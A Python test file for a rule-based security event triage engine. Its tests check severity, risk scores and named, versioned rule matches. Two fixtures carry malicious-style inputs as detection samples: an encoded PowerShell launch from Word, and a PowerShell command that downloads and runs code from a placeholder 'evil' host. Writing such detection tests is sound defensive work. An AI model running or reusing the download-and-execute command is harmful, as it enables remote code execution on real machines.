from app.services.triage_service import RULES, RULESET_VERSION, triage_event


def test_benign_event_is_informational():
    result = triage_event({"event_type": "login_success"})
    assert result.severity == "informational"
    assert result.risk_score == 0
    assert result.matched_rules == []
    assert result.rule_version == RULESET_VERSION


def test_encoded_powershell_from_office_is_flagged():
    result = triage_event({
        "event_type": "process_creation",
        "process_name": "powershell.exe",
        "parent_process": "winword.exe",
        "command_line": "powershell -enc JABjAGwAaQBlAG4A",
        "destination_ip": "203.0.113.77",
    })
    assert result.severity in ("high", "critical")
    assert result.risk_score > 50
    assert any("encoded" in r.lower() for r in result.reasons)
    # Every reason is traceable to an explicit, named, versioned rule - not a
    # black-box score (spec: "explicit, testable, explainable, versioned").
    assert result.rule_version == RULESET_VERSION
    assert set(result.matched_rules) <= {r.id for r in RULES}
    for expected in ("suspicious_process", "encoded_command", "office_macro_dropper", "external_destination"):
        assert expected in result.matched_rules
    assert len(result.matched_rules) == len(result.reasons)


def test_internal_ip_is_not_flagged_as_external():
    result = triage_event({"destination_ip": "10.0.0.5"})
    assert not any("external" in r.lower() for r in result.reasons)
    assert "external_destination" not in result.matched_rules


def test_suspicious_destination_port_rule_fires_independently():
    result = triage_event({"destination_port": 4444})
    assert result.matched_rules == ["suspicious_destination_port"]
    assert result.risk_score == 20
    assert result.severity == "medium"


def test_login_failure_burst_rule():
    result = triage_event({"event_type": "login_failure_burst"})
    assert result.matched_rules == ["login_failure_burst"]
    assert result.severity == "medium"


def test_missing_fields_never_raise_and_are_treated_as_absent():
    """An event dict with no recognizable fields at all must not crash the
    rule engine and must not spuriously match anything."""
    result = triage_event({})
    assert result.severity == "informational"
    assert result.matched_rules == []


def test_risk_score_is_capped_at_100():
    result = triage_event({
        "event_type": "process_creation",
        "process_name": "powershell.exe",
        "parent_process": "winword.exe",
        "command_line": "powershell -enc iex(new-object net.webclient).downloadstring('http://evil')",
        "destination_ip": "203.0.113.77",
        "destination_port": 4444,
    })
    assert result.risk_score <= 100
    assert result.severity == "critical"


def test_failed_login_rule_matches_canonical_event_types():
    """`failed_login` must fire on every canonical single-failed-login
    event_type spelling a normalized log source might produce - notably
    'login_failure' (the previous substring check for 'failed'+'login'
    missed this one, since the word is 'failure' not 'failed')."""
    for event_type in ("login_failure", "failed_login", "login_failed"):
        result = triage_event({"event_type": event_type})
        assert result.matched_rules == ["failed_login"], event_type
        assert result.severity == "low"
        assert result.risk_score == 10

    # A burst event fires only the burst rule, never the single-failure
    # rule too - each event_type belongs to exactly one of the two rules.
    burst = triage_event({"event_type": "login_failure_burst"})
    assert burst.matched_rules == ["login_failure_burst"]

    # An unrelated event_type must not spuriously match.
    assert triage_event({"event_type": "login_success"}).matched_rules == []


def test_every_rule_has_a_unique_id_and_version():
    """Guards the 'explicit, testable, explainable, versioned' rule registry
    requirement: no silent duplicate/overlapping rule ids."""
    ids = [r.id for r in RULES]
    assert len(ids) == len(set(ids))
    assert all(r.version for r in RULES)
